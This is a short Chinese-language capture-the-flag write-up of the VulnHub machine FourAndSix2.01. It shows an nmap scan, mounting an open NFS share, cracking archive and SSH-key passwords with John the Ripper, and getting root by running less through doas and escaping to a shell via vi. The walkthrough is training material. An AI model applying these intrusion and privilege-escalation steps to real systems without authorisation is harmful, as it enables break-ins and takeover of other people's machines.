---
title: "VulnHub · FourAndSix2.01"
published: 2024-10-11T14:14:00.000+00:00
description: "图片内没有东西，私钥链接需要密码： 方式与上面一致 SUID提权： 查找命令相关文件： 根据提示来看，使用以下命令： 然后按V来使用VI编辑器，然后输入：！sh来获得root shell 用doas的高权限运行/usr/bin/less查看"
category: "VulnHub"
tags: ["Linux"]
draft: false
lang: zh_CN
---
## IP&端口扫描

```
sudo nmap -Pn -sS -p- -sV  192.168.154.130
```

![](./img-01.webp)

## 挂载NFS

```
sudo mount -t nfs 192.168.154.130:/home/user/storage ./storage
```

## 破解解压密码

```
7z2john backup.7z > hash3
john -wordlist=/usr/share/wordlists/rockyou.txt hash3
```

## 发现图片和私钥

图片内没有东西，私钥链接需要密码：

![](./img-02.webp)

## 破解rsa私钥密码

方式与上面一致

![](./img-03.webp)

## 提权

SUID提权：

```
find / -perm -u=s -type f 2>/dev/null
```

![](./img-04.webp)

查找命令相关文件：

```
find / -name *doas* -type f 2>/dev/null
```

![](./img-05.webp)

根据提示来看，使用以下命令：

```
doas /usr/bin/less /var/log/authlog
```

然后按V来使用VI编辑器，然后输入：！sh来获得root shell

![](./img-06.webp)

## 总结

用doas的高权限运行/usr/bin/less查看/var/log/authlog，然后调用VI编辑器，通过VI编辑器可以获得高权限sh shell。